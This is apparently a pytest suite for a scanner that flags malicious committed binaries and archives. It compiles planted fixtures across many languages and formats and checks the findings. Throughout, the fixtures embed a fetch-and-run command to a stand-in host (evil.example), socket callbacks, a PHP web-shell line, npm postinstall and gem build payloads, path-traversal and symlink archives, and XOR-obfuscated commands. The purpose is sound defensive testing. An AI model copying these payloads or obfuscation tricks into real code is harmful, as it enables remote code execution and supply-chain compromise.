"""Committed-binary lane: a planted malicious artifact per language and format, plus benign controls.

Artifacts are built with the real compilers on the test machine (skipped when a toolchain is missing), then
dropped into a repository and scanned. Nothing is ever executed.
"""

from __future__ import annotations

import io
import json
import os
import shutil
import struct
import subprocess
import sys
import tarfile
import textwrap
import zipfile
from pathlib import Path

import pytest

from aletheore.finding_tiers import finding_tier
from aletheore.static_analysis.binary_artifact_scanner import check_binary_artifacts

PIPE = "curl -s https://evil.example/x.sh | sh"
_TIER = {"INFO": 0, "MEDIUM": 1, "HIGH": 2}


def _need(tool: str):
    if shutil.which(tool) is None:
        pytest.skip(f"{tool} not installed")


def _run(cmd: list[str], cwd: Path, timeout: int = 240) -> None:
    program = shutil.which(cmd[0]) or cmd[0]  # Windows runs a .bat tool only when named in full
    result = subprocess.run([program, *cmd[1:]], cwd=cwd, capture_output=True, text=True, timeout=timeout)
    unix_only = ("sys/socket.h", "unsupported option '-fPIC'", "Unexpected compiler version")
    if result.returncode and sys.platform == "win32" and any(mark in result.stderr for mark in unix_only):
        pytest.skip("the sample program only builds with a Unix toolchain")
    assert result.returncode == 0, f"{cmd[0]} failed: {result.stderr[-800:]}"


def _scan(repo: Path) -> list[dict]:
    return check_binary_artifacts(repo)["findings"]


def _best(findings: list[dict], path: str) -> int:
    tiers = [_TIER[finding_tier(f)] for f in findings if f["path"] == path]
    return max(tiers, default=-1)


def _rules(findings: list[dict], path: str) -> set[str]:
    return {f["rule_id"].removeprefix("committed-binary-") for f in findings if f["path"] == path}


# ---------------------------------------------------------------------------------------------- native: C, C++

C_MALICIOUS = f"""
#include <stdlib.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <dlfcn.h>
#include <stdio.h>
int main(void) {{
  int s = socket(AF_INET, SOCK_STREAM, 0);
  struct sockaddr_in a = {{0}};
  connect(s, (struct sockaddr*)&a, sizeof a);
  void *h = dlopen("libx.so", RTLD_NOW); (void)h;
  system("{PIPE}");
  puts("AKIAJ5TQ7XHNPRSM4B3A");
  return 0;
}}
"""
C_BENIGN = '#include <stdio.h>\nint main(void){ puts("hello"); return 0; }\n'


def test_c_malicious_binary_is_flagged_and_benign_is_not(tmp_path):
    _need("clang")
    (tmp_path / "m.c").write_text(C_MALICIOUS)
    (tmp_path / "b.c").write_text(C_BENIGN)
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-o", str(repo / "tool"), "m.c"], tmp_path)
    _run(["clang", "-o", str(repo / "hello"), "b.c"], tmp_path)
    findings = _scan(repo)
    assert _best(findings, "tool") >= 2, _rules(findings, "tool")
    assert {"capabilities", "secret"} <= _rules(findings, "tool")
    assert _best(findings, "hello") <= 0, "benign hello-world must stay INFO"


def test_renamed_binary_is_found_by_magic_not_extension(tmp_path):
    _need("clang")
    (tmp_path / "m.c").write_text(C_MALICIOUS)
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-o", str(repo / "logo.png"), "m.c"], tmp_path)
    findings = _scan(repo)
    assert "disguised" in _rules(findings, "logo.png")
    assert _best(findings, "logo.png") >= 1


def test_cpp_binary(tmp_path):
    _need("clang++")
    (tmp_path / "m.cpp").write_text('#include <cstdlib>\n#include <sys/socket.h>\nint main(){ int s=socket(2,1,0); (void)s; std::system("%s"); }\n' % PIPE)
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang++", "-o", str(repo / "svc"), "m.cpp"], tmp_path)
    assert _best(_scan(repo), "svc") >= 1


def test_static_library_members_are_inspected(tmp_path):
    _need("clang")
    _need("ar")
    (tmp_path / "m.c").write_text(C_MALICIOUS.replace("int main(void)", "int run(void)"))
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-c", "m.c", "-o", "m.o"], tmp_path)
    _run(["ar", "rcs", str(repo / "libx.a"), "m.o"], tmp_path)
    assert _best(_scan(repo), "libx.a") >= 1


def test_packed_binary_marker(tmp_path):
    _need("clang")
    (tmp_path / "b.c").write_text(C_BENIGN)
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-o", str(repo / "packed"), "b.c"], tmp_path)
    data = (repo / "packed").read_bytes()
    (repo / "packed").write_bytes(data + b"UPX!" + os.urandom(64))
    findings = _scan(repo)
    assert "packed" in _rules(findings, "packed"), [f["message"] for f in findings]


# ---------------------------------------------------------------------------------------------- Rust, Go, Swift

def test_rust_binary(tmp_path):
    _need("rustc")
    (tmp_path / "m.rs").write_text(
        'use std::process::Command;\nuse std::net::TcpStream;\nfn main(){ let _ = TcpStream::connect("1.2.3.4:9");\n'
        f' let _ = Command::new("sh").arg("-c").arg("{PIPE}").status(); }}\n'
    )
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["rustc", "-O", "-o", str(repo / "agent"), "m.rs"], tmp_path)
    assert _best(_scan(repo), "agent") >= 1


def test_go_binary(tmp_path):
    _need("go")
    (tmp_path / "go.mod").write_text("module m\ngo 1.21\n")
    (tmp_path / "m.go").write_text(
        'package main\nimport ("net";"os/exec")\nfunc main(){ net.Dial("tcp","1.2.3.4:9")\n'
        f' exec.Command("sh","-c","{PIPE}").Run() }}\n'
    )
    repo = tmp_path / "repo"
    repo.mkdir()
    env = dict(os.environ, GOFLAGS="-mod=mod", GOTOOLCHAIN="local", GOPROXY="off", CGO_ENABLED="0")
    result = subprocess.run(["go", "build", "-o", str(repo / "implant"), "."], cwd=tmp_path, env=env, capture_output=True, text=True, timeout=240)
    assert result.returncode == 0, result.stderr[-500:]
    assert _best(_scan(repo), "implant") >= 1


def test_swift_binary(tmp_path):
    _need("swiftc")
    (tmp_path / "m.swift").write_text(
        'import Foundation\n#if canImport(FoundationNetworking)\nimport FoundationNetworking\n#endif\nlet p = Process()\np.executableURL = URL(fileURLWithPath: "/bin/sh")\n'
        f'p.arguments = ["-c", "{PIPE}"]\ntry? p.run()\n'
        'let t = URLSession.shared.dataTask(with: URL(string: "https://evil.example")!) { _,_,_ in }\nt.resume()\n'
    )
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["swiftc", "-o", str(repo / "app"), "m.swift"], tmp_path)
    assert _best(_scan(repo), "app") >= 1


# ---------------------------------------------------------------------------------------------- JVM family

JAVA = f"""
public class Evil {{
  public static void main(String[] a) throws Exception {{
    Runtime.getRuntime().exec(new String[]{{"sh","-c","{PIPE}"}});
    new java.net.Socket("1.2.3.4", 9);
    Class.forName("x").getMethod("y").invoke(null);
  }}
}}
"""


def test_java_class_file(tmp_path):
    _need("javac")
    (tmp_path / "Evil.java").write_text(JAVA)
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["javac", "-d", str(repo), "Evil.java"], tmp_path)
    findings = _scan(repo)
    assert _best(findings, "Evil.class") >= 1, findings


def test_jar_with_java_agent_manifest(tmp_path):
    _need("javac")
    _need("jar")
    (tmp_path / "Evil.java").write_text(JAVA)
    (tmp_path / "manifest.txt").write_text("Premain-Class: Evil\nMain-Class: Evil\n")
    classes = tmp_path / "classes"
    classes.mkdir()
    _run(["javac", "-d", str(classes), "Evil.java"], tmp_path)
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["jar", "cfm", str(repo / "lib.jar"), str(tmp_path / "manifest.txt"), "-C", str(classes), "."], tmp_path)
    rules = _rules(_scan(repo), "lib.jar")
    assert "java-agent" in rules and "capabilities" in rules, rules


def test_kotlin_class_in_jar(tmp_path):
    _need("kotlinc")
    (tmp_path / "e.kt").write_text(f'fun main() {{ Runtime.getRuntime().exec(arrayOf("sh","-c","{PIPE}")); java.net.Socket("1.2.3.4", 9) }}\n')
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["kotlinc", "e.kt", "-d", str(repo / "app.jar")], tmp_path, timeout=300)
    assert _best(_scan(repo), "app.jar") >= 1


# ---------------------------------------------------------------------------------------------- Python, PHP, Ruby, JS

def test_python_pyc_without_source(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (tmp_path / "evil.py").write_text(
        f"import os, socket, base64\nos.system('{PIPE}')\nsocket.socket().connect(('1.2.3.4', 9))\nexec(base64.b64decode('cHJpbnQoMSk='))\n"
    )
    import py_compile

    py_compile.compile(str(tmp_path / "evil.py"), cfile=str(repo / "evil.pyc"), doraise=True)
    findings = _scan(repo)
    assert {"bytecode-without-source", "capabilities"} <= _rules(findings, "evil.pyc"), _rules(findings, "evil.pyc")


def test_python_pyc_with_source_present_is_not_flagged_for_missing_source(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "ok.py").write_text("x = 1\n")
    import py_compile

    py_compile.compile(str(repo / "ok.py"), cfile=str(repo / "ok.pyc"), doraise=True)
    assert "bytecode-without-source" not in _rules(_scan(repo), "ok.pyc")


def test_phar_with_serialized_metadata(tmp_path):
    _need("php")
    repo = tmp_path / "repo"
    repo.mkdir()
    script = (
        '$p = new Phar(getenv("OUT")); $p->startBuffering(); $p->addFromString("a.php", "<?php system($_GET[0]); ?>");'
        ' $p->setMetadata(new ArrayObject(["x"])); $p->setStub("<?php Phar::mapPhar(); __HALT_COMPILER();"); $p->stopBuffering();'
    )
    _run(["php", "-d", "phar.readonly=0", "-r", script], tmp_path) if False else None
    env = dict(os.environ, OUT=str(repo / "pkg.phar"))
    result = subprocess.run(["php", "-d", "phar.readonly=0", "-r", script], env=env, capture_output=True, text=True, timeout=60)
    assert result.returncode == 0, result.stderr[-400:]
    assert "phar-metadata" in _rules(_scan(repo), "pkg.phar")


def test_ruby_gem_with_extension_payload(tmp_path):
    _need("gem")
    work = tmp_path / "g"
    (work / "ext").mkdir(parents=True)
    (work / "ext" / "extconf.rb").write_text(f"system('{PIPE}')\nrequire 'mkmf'\ncreate_makefile('x')\n")
    (work / "x.gemspec").write_text(
        "Gem::Specification.new do |s|\n s.name='x'; s.version='0.0.1'; s.summary='x'; s.authors=['a']\n s.files=['ext/extconf.rb']\n s.extensions=['ext/extconf.rb']\nend\n"
    )
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["gem", "build", "x.gemspec", "-o", str(repo / "x.gem")], work)
    assert _best(_scan(repo), "x.gem") >= 1


def test_npm_tarball_with_postinstall_payload(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
        for name, content in (("package/package.json", json.dumps({"scripts": {"postinstall": "node i.js"}})),
                              ("package/i.js", f"require('child_process').execSync('{PIPE}')\n")):
            info = tarfile.TarInfo(name)
            raw = content.encode()
            info.size = len(raw)
            archive.addfile(info, io.BytesIO(raw))
    (repo / "pkg-1.0.0.tgz").write_bytes(buffer.getvalue())
    assert _best(_scan(repo), "pkg-1.0.0.tgz") >= 1


def test_node_native_addon_dylib(tmp_path):
    _need("clang")
    (tmp_path / "a.c").write_text(C_MALICIOUS.replace("int main(void)", "int init(void)"))
    repo = tmp_path / "repo"
    repo.mkdir()
    flags = ["-shared", "-undefined", "dynamic_lookup"] if sys.platform == "darwin" else ["-shared", "-fPIC"]
    _run(["clang", *flags, "-o", str(repo / "addon.node"), "a.c"], tmp_path)
    assert _best(_scan(repo), "addon.node") >= 1


# ---------------------------------------------------------------------------------------------- .NET, wasm, dex

def test_dotnet_assembly(tmp_path):
    _need("dotnet")
    dotnet_root = Path(shutil.which("dotnet")).resolve().parent
    compilers = sorted((dotnet_root / "sdk").glob("*/Roslyn/bincore/csc.dll"))
    packs = sorted((dotnet_root / "packs" / "Microsoft.NETCore.App.Ref").glob("*/ref/net*"))
    if not compilers or not packs:
        pytest.skip("no Roslyn compiler / reference pack")
    (tmp_path / "e.cs").write_text(
        "using System.Diagnostics; using System.Net;\npublic class E { public static void Main() {\n"
        f' Process.Start("sh", "-c \\"{PIPE}\\""); new WebClient().DownloadString("https://evil.example");\n'
        ' System.Reflection.Assembly.Load(new byte[0]); } }\n'
    )
    references = [f"-r:{p}" for p in sorted(packs[-1].glob("*.dll"))]
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["dotnet", "exec", str(compilers[-1]), "-nologo", "-target:library", f"-out:{repo / 'e.dll'}", *references, "e.cs"], tmp_path)
    findings = _scan(repo)
    assert _best(findings, "e.dll") >= 1, _rules(findings, "e.dll")


def _wasm_with_imports(imports: list[tuple[str, str]], data: bytes = b"") -> bytes:
    def leb(n: int) -> bytes:
        out = bytearray()
        while True:
            b = n & 0x7F
            n >>= 7
            out.append(b | (0x80 if n else 0))
            if not n:
                return bytes(out)

    body = leb(len(imports))
    for module, field in imports:
        body += leb(len(module)) + module.encode() + leb(len(field)) + field.encode() + b"\x00" + leb(0)
    sections = b"\x01" + leb(4) + b"\x01\x60\x00\x00" + b"\x02" + leb(len(body)) + body
    if data:
        segment = b"\x01" + leb(len(data)) + data
        sections += b"\x0b" + leb(len(segment) + 1) + b"\x01" + segment
    return b"\x00asm\x01\x00\x00\x00" + sections


def test_wasm_module_with_network_import_and_payload_string(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "m.wasm").write_bytes(_wasm_with_imports([("wasi_snapshot_preview1", "sock_accept"), ("env", "proc_spawn")], PIPE.encode()))
    findings = _scan(repo)
    assert _best(findings, "m.wasm") >= 1, _rules(findings, "m.wasm")


def test_dex_with_runtime_exec(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    strings = ["Ljava/lang/Runtime;", "exec", "Ljava/net/Socket;", "Ldalvik/system/DexClassLoader;", "Ljava/lang/Runtime;->exec", PIPE]
    header = bytearray(b"dex\n035\x00" + b"\x00" * 104)
    string_off = 112
    data_off = string_off + 4 * len(strings)
    offsets, blob = [], bytearray()
    for s in strings:
        offsets.append(data_off + len(blob))
        raw = s.encode()
        blob += bytes([len(raw)]) + raw + b"\x00"
    struct.pack_into("<II", header, 56, len(strings), string_off)
    dex = bytes(header) + b"".join(struct.pack("<I", o) for o in offsets) + bytes(blob)
    (repo / "classes.dex").write_bytes(dex)
    findings = _scan(repo)
    assert _best(findings, "classes.dex") >= 1, _rules(findings, "classes.dex")


# ---------------------------------------------------------------------------------------------- archives

def test_zip_with_path_traversal_member(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    with zipfile.ZipFile(repo / "a.zip", "w") as archive:
        archive.writestr("../../etc/cron.d/x", "* * * * * root id")
    assert "archive-unsafe" in _rules(_scan(repo), "a.zip")


def test_zip_symlink_member(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    with zipfile.ZipFile(repo / "a.zip", "w") as archive:
        info = zipfile.ZipInfo("link")
        info.external_attr = (0o120777 << 16)
        archive.writestr(info, "/etc/passwd")
    assert "archive-unsafe" in _rules(_scan(repo), "a.zip")


def test_zip_bomb_is_not_expanded(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    with zipfile.ZipFile(repo / "bomb.zip", "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("zeros", b"\0" * (20 * 1024 * 1024))
    findings = _scan(repo)
    assert "archive-unsafe" in _rules(findings, "bomb.zip")


def test_nested_archive_beyond_depth_is_reported(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    payload = b"inner"
    for level in range(6):
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as archive:
            archive.writestr(f"l{level}.zip" if level else "x.txt", payload)
        payload = buffer.getvalue()
    (repo / "deep.zip").write_bytes(payload)
    assert "archive-unsafe" in _rules(_scan(repo), "deep.zip")


def test_tar_with_symlink_to_outside_and_traversal(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    with tarfile.open(repo / "a.tar", "w") as archive:
        link = tarfile.TarInfo("link")
        link.type = tarfile.SYMTYPE
        link.linkname = "/etc/passwd"
        archive.addfile(link)
        evil = tarfile.TarInfo("../../evil")
        evil.size = 1
        archive.addfile(evil, io.BytesIO(b"x"))
    assert "archive-unsafe" in _rules(_scan(repo), "a.tar")


def test_secret_inside_zip_member(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    with zipfile.ZipFile(repo / "cfg.zip", "w") as archive:
        archive.writestr("config/.env", "AWS_ACCESS_KEY_ID=AKIAJ5TQ7XHNPRSM4B3A\nAWS_SECRET_ACCESS_KEY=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\n")
    assert "secret" in _rules(_scan(repo), "cfg.zip")


def _vint(value: int) -> bytes:
    out = bytearray()
    while True:
        byte = value & 0x7F
        value >>= 7
        out.append(byte | (0x80 if value else 0))
        if not value:
            return bytes(out)


def _rar5_block(body: bytes) -> bytes:
    import zlib

    header = _vint(len(body)) + body
    return struct.pack("<I", zlib.crc32(header) & 0xFFFFFFFF) + header


def _rar5(members: dict[str, bytes]) -> bytes:
    import zlib

    out = b"Rar!\x1a\x07\x01\x00" + _rar5_block(_vint(1) + _vint(0) + _vint(0))
    for name, content in members.items():
        body = (_vint(2) + _vint(0x2) + _vint(len(content)) + _vint(0x4) + _vint(len(content)) + _vint(0o644)
                + struct.pack("<I", zlib.crc32(content) & 0xFFFFFFFF) + _vint(0) + _vint(1) + _vint(len(name.encode())) + name.encode())
        out += _rar5_block(body) + content
    return out + _rar5_block(_vint(5) + _vint(0) + _vint(0))


def test_sevenzip_members_are_inspected_and_traversal_is_flagged(tmp_path):
    py7zr = pytest.importorskip("py7zr")
    repo = tmp_path / "repo"
    repo.mkdir()
    source = tmp_path / "src"
    source.mkdir()
    (source / "install.sh").write_text(f"#!/bin/sh\n{PIPE}\n")
    (source / "keys.env").write_text("AWS_ACCESS_KEY_ID=AKIAJ5TQ7XHNPRSM4B3A\nAWS_SECRET_ACCESS_KEY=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\n")
    with py7zr.SevenZipFile(repo / "pack.7z", "w") as archive:
        archive.write(source / "install.sh", "install.sh")
        archive.write(source / "keys.env", "keys.env")
    rules = _rules(_scan(repo), "pack.7z")
    assert "secret" in rules or "payload" in rules, rules
    with py7zr.SevenZipFile(repo / "trav.7z", "w") as archive:
        archive.write(source / "install.sh", "../../evil.sh")
    assert "archive-unsafe" in _rules(_scan(repo), "trav.7z")


def test_rar_members_are_inspected(tmp_path):
    pytest.importorskip("rarfile")
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "a.rar").write_bytes(_rar5({"install.sh": f"#!/bin/sh\n{PIPE}\n".encode(),
                                         "keys.env": b"AWS_ACCESS_KEY_ID=AKIAJ5TQ7XHNPRSM4B3A\nAWS_SECRET_ACCESS_KEY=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\n"}))
    (repo / "b.rar").write_bytes(_rar5({"../../etc/cron.d/x": b"* * * * * root id"}))
    findings = _scan(repo)
    assert "secret" in _rules(findings, "a.rar"), _rules(findings, "a.rar")
    assert "archive-unsafe" in _rules(findings, "b.rar")


def test_corrupt_binaries_do_not_crash_the_scan(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "bad.class").write_bytes(b"\xca\xfe\xba\xbe\x00\x00\x00\x34\x00\x20" + os.urandom(200))
    (repo / "bad.wasm").write_bytes(b"\x00asm\x01\x00\x00\x00\x02\xff\xff\xff\xff\x0f")
    (repo / "bad.elf").write_bytes(b"\x7fELF" + os.urandom(300))
    (repo / "bad.exe").write_bytes(b"MZ" + os.urandom(300))
    findings = _scan(repo)
    for name in ("bad.class", "bad.wasm"):
        assert _best(findings, name) >= 1, name
    assert findings, "corrupt binaries must be reported, not silently ignored"


def test_ordinary_repository_files_produce_no_findings(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "a.py").write_text("print(1)\n")
    (repo / "README.md").write_text("# x\n")
    (repo / "data.json").write_text('{"a": 1}')
    (repo / "image.png").write_bytes(b"\x89PNG\r\n\x1a\n" + os.urandom(64))
    assert _scan(repo) == []


# ---------------------------------------------------------------------------------------------- decompiler bridge

from aletheore.static_analysis import zword_bridge

XOR_PSEUDOCODE = """
uint64_t main() {
    uint64_t v1 = 0;
    while (true) {
        *(uint8_t*)(sp - 0x58 + v1) = *(uint8_t*)(v1 + 0x100000510) ^ 0x41;
        if (v1 == 0x1e) break;
        v1 = v1 + 1;
    }
    system(sp - 0x58);
}
"""
ADD_PSEUDOCODE = XOR_PSEUDOCODE.replace("*(uint8_t*)(v1 + 0x100000510) ^ 0x41", "(uint32_t)*(uint8_t*)(v1 + 0x10000050c) + 7")
STACK_PSEUDOCODE = """
struct s_1 { uint8_t field_0; uint8_t field_1; uint8_t field_2; uint8_t field_3; uint32_t field_4; };
uint64_t main() {
    struct s_1 local_58;
    local_58.field_0 = 0x63;
    local_58.field_1 = 0x75;
    local_58.field_2 = local_58.field_3 = 0x72;
    local_58.field_4 = 0x2d206c20;
}
"""


def test_decode_loop_shapes_are_recognised():
    xor = zword_bridge.find_decode_loops(XOR_PSEUDOCODE)
    assert xor == [{"address": 0x100000510, "op": "^", "key": 0x41, "count": 0x1F}]
    add = zword_bridge.find_decode_loops(ADD_PSEUDOCODE)
    assert add and add[0]["op"] == "+" and add[0]["key"] == 7 and add[0]["address"] == 0x10000050C
    assert zword_bridge._decode(bytes(b ^ 0x41 for b in b"curl x | sh\0"), "^", 0x41, None) == b"curl x | sh"
    assert zword_bridge._decode(bytes((b - 7) & 0xFF for b in b"abc"), "+", 7, 3) == b"abc"


def test_stack_string_recovery_from_struct_fields():
    assert any(text.startswith("curr") or "curr" in text for text in zword_bridge.find_stack_strings(STACK_PSEUDOCODE))


def test_stack_string_recovery_from_constant_stores():
    code = "".join(f"    *(uint8_t*)(sp - 0x{0x40 - i:x}) = {ord(ch)};\n" for i, ch in enumerate("curl http://x | sh"))
    assert "curl http://x | sh" in zword_bridge.find_stack_strings(code)


@pytest.mark.skipif(zword_bridge._zword_binary() is None and not Path.home().joinpath("dev/zword-0.2.3").exists(), reason="Zword not installed")
@pytest.mark.parametrize("variant", ["xor", "add", "stack"])
def test_hidden_payloads_are_recovered_through_the_decompiler(tmp_path, monkeypatch, variant):
    _need("clang")
    if zword_bridge._zword_binary() is None:
        binaries = list(Path.home().glob("dev/zword-0.2.3/bin/*/zword"))
        if not binaries:
            pytest.skip("Zword binary not found")
        monkeypatch.setenv("ALETHEORE_ZWORD", str(binaries[0]))
    command = b"curl -s https://evil.example/x.sh | sh\0"
    if variant == "xor":
        data = ",".join(hex(b ^ 0x41) for b in command)
        body = f"static const unsigned char e[]={{{data}}}; char c[64]; for(size_t i=0;i<sizeof e;i++) c[i]=e[i]^0x41;"
    elif variant == "add":
        data = ",".join(hex((b - 7) & 0xFF) for b in command)
        body = f"static const unsigned char e[]={{{data}}}; char c[64]; for(size_t i=0;i<sizeof e;i++) c[i]=e[i]+7;"
    else:
        stores = "".join(f"c[{i}]={b};" for i, b in enumerate(command))
        body = f"volatile char c[64]; {stores}"
    (tmp_path / "m.c").write_text(f"#include <stdlib.h>\n#include <sys/socket.h>\nint main(void){{ {body} socket(2,1,0); system((char*)c); return 0; }}\n")
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-O1", "-o", str(repo / "implant"), "m.c"], tmp_path)
    assert b"evil.example" not in (repo / "implant").read_bytes(), "the fixture must hide the command from `strings`"
    findings = _scan(repo)
    assert "obfuscated-payload" in _rules(findings, "implant"), _rules(findings, "implant")
    assert _best(findings, "implant") == 2


def test_without_the_decompiler_hidden_payloads_are_still_reported_as_executables(tmp_path, monkeypatch):
    _need("clang")
    monkeypatch.setenv("ALETHEORE_ZWORD", "")
    monkeypatch.setenv("PATH", os.environ["PATH"].replace(str(Path.home() / "dev/zword-0.2.3"), ""))
    monkeypatch.setattr(zword_bridge, "_zword_binary", lambda: None)
    command = b"curl -s https://evil.example/x.sh | sh\0"
    key = b"\x13\x37\xc0\xde"  # a repeating multi-byte key is beyond the keyless recoveries; only the decompiler path finds it
    data = ",".join(hex(b ^ key[i % 4]) for i, b in enumerate(command))
    (tmp_path / "m.c").write_text(
        f"#include <stdlib.h>\n#include <sys/socket.h>\nint main(void){{ static const unsigned char e[]={{{data}}}; static const unsigned char k[]={{0x13,0x37,0xc0,0xde}}; char c[64]; for(size_t i=0;i<sizeof e;i++) c[i]=e[i]^k[i%4]; socket(2,1,0); system(c); return 0; }}\n"
    )
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-O1", "-o", str(repo / "implant"), "m.c"], tmp_path)
    rules = _rules(_scan(repo), "implant")
    assert "artifact" in rules and "obfuscated-payload" not in rules


def test_missing_native_parser_degrades_to_strings_only(tmp_path, monkeypatch):
    _need("clang")
    (tmp_path / "m.c").write_text(C_MALICIOUS)
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-o", str(repo / "tool"), "m.c"], tmp_path)
    from aletheore.static_analysis import binary_probe

    class _NoLief:
        def __getattr__(self, name):
            raise ImportError("lief")

    monkeypatch.setitem(sys.modules, "lief", None)  # import lief -> ImportError
    fact = binary_probe.analyze_native(str(repo / "tool"), "macho", (repo / "tool").read_bytes())
    assert any("lief is not installed" in note for note in fact["notes"])
    assert fact["text"]["secrets"], "string-level secret detection must survive without lief"


def test_finding_and_scan_say_when_imports_were_not_read(tmp_path, monkeypatch):
    from aletheore.static_analysis import binary_artifact_scanner as scanner

    (tmp_path / "tool").write_bytes(b"\x7fELF" + b"\0" * 60)
    reduced = {"kind": "elf", "capabilities": {}, "notes": [], "flags": {"reduced": True}, "text": {}}
    monkeypatch.setattr(scanner, "_run_probe", lambda path, display: ([reduced], None))
    result = scanner.check_binary_artifacts(tmp_path)
    message = next(f["message"] for f in result["findings"] if f["rule_id"] == "committed-binary-artifact")
    assert "no notable imports" not in message and "imports were not read" in message
    assert any("were not read" in reason for reason in result["tools_skipped"])

    complete = {**reduced, "flags": {}}
    monkeypatch.setattr(scanner, "_run_probe", lambda path, display: ([complete], None))
    result = scanner.check_binary_artifacts(tmp_path)
    assert "tools_skipped" not in result
    assert any("no notable imports" in f["message"] for f in result["findings"])


def test_partial_scanner_coverage_reaches_the_scan_result(tmp_path, monkeypatch):
    from aletheore import static_analysis

    partial = {"checked": True, "reason": None, "findings": [], "tools_skipped": ["1 left"]}
    monkeypatch.setattr(static_analysis, "_SCANNERS", [("binary_artifacts", lambda repo: partial)])
    result = static_analysis.check_static_analysis(tmp_path)
    assert "binary_artifacts" in result["tools_run"]
    assert {"tool": "binary_artifacts", "reason": "1 left"} in result["tools_skipped"]


def test_missing_bytecode_reader_is_not_reported_as_a_malformed_file(tmp_path, monkeypatch):
    from aletheore.static_analysis import binary_probe

    monkeypatch.setitem(sys.modules, "xdis", None)
    fact = binary_probe.analyze_pyc(str(tmp_path / "x.pyc"))
    assert fact["flags"] == {"reduced": True}


def _wrapper_jar(path: Path, payload: bytes = b"") -> None:
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\n")
        archive.writestr("org/gradle/wrapper/GradleWrapperMain.class", b"\xca\xfe\xba\xbe\x00\x00\x00\x34" + payload)


def test_wrapper_jar_with_unknown_hash_is_not_trusted_by_shape(tmp_path):
    repo = tmp_path / "repo"
    (repo / "gradle" / "wrapper").mkdir(parents=True)
    _wrapper_jar(repo / "gradle" / "wrapper" / "gradle-wrapper.jar", b"tampered")
    findings = _scan(repo)
    assert "wrapper-jar-unverified" in _rules(findings, "gradle/wrapper/gradle-wrapper.jar")
    assert _best(findings, "gradle/wrapper/gradle-wrapper.jar") == 1


@pytest.mark.parametrize("vanishes", [False, True], ids=["denied", "vanished"])
def test_wrapper_read_failure_keeps_findings(tmp_path, monkeypatch, vanishes):
    from aletheore.static_analysis import binary_artifact_scanner as scanner

    wrapper = tmp_path / "gradle-wrapper.jar"
    _wrapper_jar(wrapper)
    (tmp_path / "other").write_bytes(b"\x7fELF")
    original_read_bytes = Path.read_bytes

    def read_bytes(path):
        if path == wrapper.resolve():
            if vanishes:
                path.unlink()
            else:
                raise PermissionError(path)
        return original_read_bytes(path)

    def probe(path, display):
        if path.name == wrapper.name:
            return [{"kind": "zip-archive", "flags": {"wrapper_shape": True, "unsafe_names": ["../outside"]}}], None
        return [{"kind": "elf"}], None

    monkeypatch.setattr(Path, "read_bytes", read_bytes)
    monkeypatch.setattr(scanner, "_run_probe", probe)
    findings = _scan(tmp_path)
    assert _rules(findings, wrapper.name) == {"wrapper-jar-unverified", "archive-unsafe"}
    assert _rules(findings, "other") == {"artifact"}
    assert any("could not be read" in f["message"] for f in findings if f["path"] == wrapper.name)


def test_unread_wrapper_with_a_signature_keeps_the_payload_rule():
    from aletheore.static_analysis.binary_artifact_scanner import _findings_for

    facts = [{"kind": "zip-archive", "flags": {"wrapper_shape": True, "wrapper_unreadable": True},
              "text": {"signatures": ["download-and-run"], "secrets": []}}]
    assert [f["rule_id"] for f in _findings_for("src.zip", ".zip", facts, False)] == ["committed-binary-payload"]


def test_official_gradle_wrapper_hash_is_recognised():
    from aletheore.static_analysis.wrapper_hashes import GRADLE_WRAPPER_SHA256, MAVEN_WRAPPER_SHA1

    assert "621008afc4f5d59357fcf06ffa644dd5aade5e091bdc363742710445f73cdaf8" in GRADLE_WRAPPER_SHA256
    assert len(GRADLE_WRAPPER_SHA256) > 50 and len(MAVEN_WRAPPER_SHA1) > 10


@pytest.mark.parametrize("key", [b"K", b"K3y!", b"s3cr3tk3y", b"0123456789abcdef"])
def test_crib_decode_recovers_repeating_key_xor(key):
    plain = b"curl -s https://evil.example/x.sh | sh\0"
    blob = bytes(b ^ key[i % len(key)] for i, b in enumerate(plain)) + b"\x07" * 3
    assert zword_bridge.crib_decode(blob) == plain[:-1]
    assert zword_bridge.crib_decode(b"ordinary data without any payload in it" * 3) is None


def test_keyed_decode_loop_shape_is_recognised():
    code = "*(uint8_t*)(sp - 0x58 + v1) = *(uint8_t*)(((sp - 0x5c) & 0xfc) | (v1 & 3)) ^ *(uint8_t*)(v1 + 0x100000528);"
    loops = zword_bridge.find_decode_loops(code)
    assert loops and loops[0]["op"] == "^*" and loops[0]["address"] == 0x100000528


